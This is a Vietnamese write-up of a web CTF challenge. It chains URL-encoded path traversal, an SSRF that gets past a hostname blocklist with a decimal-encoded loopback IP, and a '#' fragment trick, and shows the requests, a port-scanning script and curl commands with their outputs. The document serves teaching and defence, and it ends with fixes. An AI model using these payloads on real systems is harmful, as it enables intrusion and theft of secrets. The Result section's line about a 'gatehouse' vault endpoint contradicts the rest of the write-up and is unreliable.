# bi0sCTF 2026 - NeverTrust
## 1. Thông tin chung

* **Giải đấu:** bi0sCTF 2026
* **Thể loại:** Web
* **Độ khó:** Easy
* **Điểm số:** 100 pts
* **Mô tả đề bài:** I trusted, will you ??
* **File đính kèm:** 
## 2. Phân tích ban đầu (Reconnaissance)
### 2.1. File cấu hình theme (`themes/amazhip.json`)

Quy định tên hai custom header dùng ở gateway: `X-Amazhip-Url` và `X-Amazhip-Token`.

```json
{
  "id": "amazhip",
  "title": "Amazhip Ticket Lookup",
  "subtitle": "Query your Jira site from the browser.",
  "url_label": "Jira site URL",
  "url_placeholder": "[https://site.example](https://site.example)",
  "token_label": "Personal access token",
  "token_placeholder": "paste your token",
  "button": "Query tickets",
  "result_label": "Jira response",
  "url_header": "X-Amazhip-Url",
  "token_header": "X-Amazhip-Token",
  "accent": "#264653",
  "footer": "Results are not cached.",
  "icon": "ticket"
}
````

### 2.2. Script khởi động

Xóa biến `FLAG` và `GZCTF_FLAG` khỏi môi trường sau khi gán vào `_flag`, sinh ngẫu nhiên `SERVICE_KEY` (`ops-...`) và `ADMIN_PREFIX` (`/ops/v2/...`) nếu chưa có, ghi ra `runtime/ops.json`, đẩy `_flag` qua `stdin` vào `internal.py` chạy nền, rồi khởi chạy `app.py`.

Bash

```
#!/bin/sh
cd "$(dirname "$0")" || exit 1

if [ -z "$FLAG" ]; then
  echo "FLAG must be set" >&2
  exit 1
fi
_flag="$FLAG"
unset FLAG GZCTF_FLAG
if [ -z "$SERVICE_KEY" ]; then
  SERVICE_KEY="ops-$(head -c 3 /dev/urandom | od -An -tx1 | tr -d ' \n')"
fi
if [ -z "$ADMIN_PREFIX" ]; then
  ADMIN_PREFIX="/ops/v2/$(head -c 4 /dev/urandom | od -An -tx1 | tr -d ' \n')"
fi
export SERVICE_KEY ADMIN_PREFIX
mkdir -p runtime
printf '{"service_key": "%s", "admin_prefix": "%s"}\n' "$SERVICE_KEY" "$ADMIN_PREFIX" > runtime/ops.json
printf '%s' "$_flag" | python3 internal.py &
unset _flag
exec python3 app.py
```

### 2.3. Dịch vụ nội bộ (`internal.py`)

Lắng nghe trên `127.0.0.1:<PORT>` (mặc định port ngẫu nhiên `9000–9999` qua `INTERNAL_PORT`), cung cấp `/rest/api/2/myself` và hai endpoint quản trị dưới `{ADMIN_PREFIX}`:

- `{ADMIN_PREFIX}/audit/export`: yêu cầu `Authorization: Bearer <SERVICE_KEY>`, sinh `ticket` ngẫu nhiên lưu trong `_tickets` và trả về đường dẫn tải.
    
- `{ADMIN_PREFIX}/audit/download?ticket=<ticket>`: kiểm tra và tiêu thụ một lần `ticket` trong `_tickets`, sau đó trả về `{"export": "audit-2026-11", "flag": FLAG}`.
    

Python

```
SERVICE_KEY = os.environ.get("SERVICE_KEY", "")
if not SERVICE_KEY.startswith("ops-"):
    sys.exit("SERVICE_KEY must be set and start with 'ops-'")

ADMIN_PREFIX = os.environ.get("ADMIN_PREFIX", "")
if not ADMIN_PREFIX.startswith("/ops/v2/"):
    sys.exit("ADMIN_PREFIX must be set and start with '/ops/v2/'")

FLAG = sys.stdin.read().strip()
if not FLAG:
    sys.exit("FLAG must be set")

EXPORT_PATH = f"{ADMIN_PREFIX}/audit/export"
DOWNLOAD_PATH = f"{ADMIN_PREFIX}/audit/download"
PORT = int(os.environ.get("INTERNAL_PORT", random.randint(9000, 9999)))

_tickets: set[str] = set()
_tickets_lock = threading.Lock()
```

Python

```
        if path == "/rest/api/2/myself":
            return self.send_json(200, {"accountId": "svc-internal", "role": "service"})

        if path == EXPORT_PATH:
            auth = self.headers.get("Authorization", "")
            token = auth[len("Bearer "):] if auth.startswith("Bearer ") else ""
            if token != SERVICE_KEY:
                return self.send_json(401, {"error": "service key required"})
            ticket = secrets.token_hex(8)
            with _tickets_lock:
                _tickets.add(ticket)
            return self.send_json(
                200,
                {
                    "export": "audit-2026-11",
                    "download": f"{DOWNLOAD_PATH}?ticket={ticket}",
                },
            )

        if path == DOWNLOAD_PATH:
            ticket = query.get("ticket", [""])[0]
            with _tickets_lock:
                valid = ticket in _tickets
                _tickets.discard(ticket)
            if not valid:
                return self.send_json(403, {"error": "invalid or used ticket"})
            return self.send_json(200, {"export": "audit-2026-11", "flag": FLAG})
```

### 2.4. Gateway công khai (`app.py`)

Lắng nghe trên `0.0.0.0:8000` (hoặc `$PORT`), phục vụ giao diện `/`, đọc file qua `/assets`, và thực hiện proxy request qua `/api/query`.

Python

```
ASSETS_DIR = os.path.join(HERE, "web", "assets")

PORT = int(os.environ.get("PORT", "8000"))
THEME_ID = os.environ.get("THEME", "amazhip")
SERVICE_KEY = os.environ.get("SERVICE_KEY", "")
if not SERVICE_KEY.startswith("ops-"):
    raise SystemExit("SERVICE_KEY must be set and start with 'ops-'")

BLOCKLIST = (
    "localhost",
    "127",
    "0.0.0.0",
    "::1",
    "169.254",
    "10.",
    "192.168.",
    "172.16.",
)
```

Python

```
def host_is_blocked(host: str) -> bool:
    h = host.lower()
    return any(item in h for item in BLOCKLIST)
```

## 3. Lỗ hổng và nguyên nhân gốc rễ
### Nguyên nhân gốc rễ
1. **Path Traversal tại `/assets` (`app.py`):**
    
    - Kiểm tra `if ".." in raw_query:` chỉ chạy trên chuỗi query thô trước khi giải mã URL, nên bị lách bằng `%2e%2e`.
        
    - Sau khi `parse_qs` giải mã, `os.path.normpath(os.path.join(ASSETS_DIR, name))` chuẩn hóa đường dẫn ra ngoài `ASSETS_DIR` (`<HERE>/web/assets`) và đọc tối đa 8192 bytes của file bất kỳ.
        

```Python
    def send_asset(self):
        raw_query = urlparse(self.path).query
        if ".." in raw_query:
            return self.send_json(400, {"error": "bad asset name"})
        name = parse_qs(raw_query).get("name", [""])[0]
        full = os.path.normpath(os.path.join(ASSETS_DIR, name))
        if not os.path.isfile(full):
            return self.send_json(404, {"error": "asset not found"})
        with open(full, "rb") as fh:
            body = fh.read(8192)
```

2. **SSRF & Lách `BLOCKLIST` tại `/api/query` (`app.py`):**
    
    - `host_is_blocked` kiểm tra substring trên `parsed.hostname` với `BLOCKLIST`. IP `127.0.0.1` viết ở dạng số nguyên thập phân là `2130706433`, không chứa chuỗi con nào trong `BLOCKLIST`.
        

```Python
        url = self.headers.get(URL_HEADER, "")
        token = self.headers.get(TOKEN_HEADER, "")

        if not url or not token:
            return self.send_json(401, {"error": f"set {URL_HEADER} and {TOKEN_HEADER}"})

        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            return self.send_json(400, {"error": f"{URL_HEADER} must be an http(s) URL"})

        if host_is_blocked(parsed.hostname):
            return self.send_json(403, {"error": f"host '{parsed.hostname}' is blocked"})

        target = url.rstrip("/") + "/rest/api/2/myself"
        req = urllib.request.Request(target, headers={"Authorization": f"Bearer {token}"})
```

3. **Ghép cố định `/rest/api/2/myself` (`app.py`):**
    
    - `target = url.rstrip("/") + "/rest/api/2/myself"` luôn nối thêm `/rest/api/2/myself` vào cuối `url`. Đặt ký tự `#` ở cuối `url` khiến phần `/rest/api/2/myself` trở thành fragment phía client/urllib và không được gửi như một phần path HTTP đến `internal.py`
### Các bước thực hiện
#### Tìm key
>
```HTTP 
GET /assets?name=%2e%2e/%2e%2e/runtime/ops.json HTTP/1.1
Host: 3.111.13.29:40563
```

```Json
{"service_key": "ops-be8f0b", "admin_prefix": "/ops/v2/131bc397"}
```
#### Tìm port hợp lệ: 
>
```python
import json
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor

BASE = "http://3.111.13.29:40563"
SERVICE_KEY = "ops-be8f0b"


def query(url_val: str, token_val: str = SERVICE_KEY) -> dict:
    req = urllib.request.Request(
        f"{BASE}/api/query",
        method="GET",
        headers={
            "X-Amazhip-Url": url_val,
            "X-Amazhip-Token": token_val,
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=6) as resp:
            return json.loads(resp.read().decode("utf-8", errors="replace"))
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", errors="replace")
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            return {"error": raw}


def check_port(port: int):
    data = query(f"http://2130706433:{port}")
    if data.get("upstream_status") == 200 and "svc-internal" in data.get("upstream_body", ""):
        return port
    return None


def main():
    with ThreadPoolExecutor(max_workers=40) as pool:
        for port in pool.map(check_port, range(9000, 10000)):
            if port is not None:
                print(f"[+] Found port: {port}")
                return

    print("[-] Không tìm thấy port trong khoảng 9000-9999")


if __name__ == "__main__":
    main()
```
OUTPUT:
```
[+] Found port: 9990
```

#### Tìm ticket.
>
```bash
curl -i -X GET "http://3.111.13.29:40563/api/query" \  
 -H "X-Amazhip-Url: http://2130706433:9990/ops/v2/131bc397/audit/export#" \  
 -H "X-Amazhip-Token: ops-be8f0b"  
```
OUPUT:
```
HTTP/1.0 200 OK  
Server: Gateway/1.0 Python/3.12.16  
Date: Sat, 05 Dec 2026 05:36:14 GMT  
Content-Type: application/json  
Content-Length: 253  
  
{  
 "fetched": "http://2130706433:9990/ops/v2/131bc397/audit/export#/rest/api/2/mysel  
f",  
 "upstream_status": 200,  
 "upstream_body": "{\n  \"export\": \"audit-2026-11\",\n  \"download\": \"/ops/v2/  
131bc397/audit/download?ticket=cae45eb9bb4d11b2\"\n}"  
}%
```

#### Tìm flag.
>
```bash                           
curl -i -X GET "http://3.111.13.29:40563/api/query" \  
 -H "X-Amazhip-Url: http://2130706433:9990/ops/v2/131bc397/audit/download?ticket=c  
ae45eb9bb4d11b2#" \  
 -H "X-Amazhip-Token: ops-be8f0b"
```
OUPUT:
```
HTTP/1.0 200 OK  
Server: Gateway/1.0 Python/3.12.16  
Date: Sat, 05 Dec 2026 05:36:49 GMT  
Content-Type: application/json  
Content-Length: 253  
  
{  
 "fetched": "http://2130706433:9990/ops/v2/131bc397/audit/download?ticket=cae45eb9  
bb4d11b2#/rest/api/2/myself",  
 "upstream_status": 200,  
 "upstream_body": "{\n  \"export\": \"audit-2026-11\",\n  \"flag\": \"bi0sCTF{uDby  
8n6hyj9jLRq6NjBaYA==}\"\n}"  
}% 
```
## 4. Kết quả (Flag)

Truy cập thành công `GET /api/vault/org_gatehouse_internal_01/secrets` và nhận flag trong secret `GATEHOUSE_INTERNAL_MASTER_TOKEN`: 
```
bi0sCTF{uDb  
y8n6hyj9jLRq6NjBaYA==}
```

## 5. Khuyến nghị khắc phục

- **Flag:** `bi0sCTF{uDby8n6hyj9jLRq6NjBaYA==}`
    
- **Khuyến nghị khắc phục:**
    
    - Ở `/assets`, giải mã/chuẩn hóa đường dẫn bằng `os.path.realpath` và kiểm tra đường dẫn bắt đầu bằng `os.path.realpath(ASSETS_DIR) + os.sep` (kết hợp whitelist tên file hợp lệ).
        
    - Ở `/api/query`, phân giải địa chỉ IP thực tế (bao gồm kiểm tra các biểu diễn IP khác và dải loopback/private/link-local như `127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16`, `::1`), tắt tự động theo dõi redirect sang đích nội bộ, và giới hạn rate-limit/timeout.
        
    - Không lưu bí mật (`SERVICE_KEY`, `ADMIN_PREFIX`) ra file nằm trong cây thư mục có thể bị truy cập bởi gateway nếu không bắt buộc.
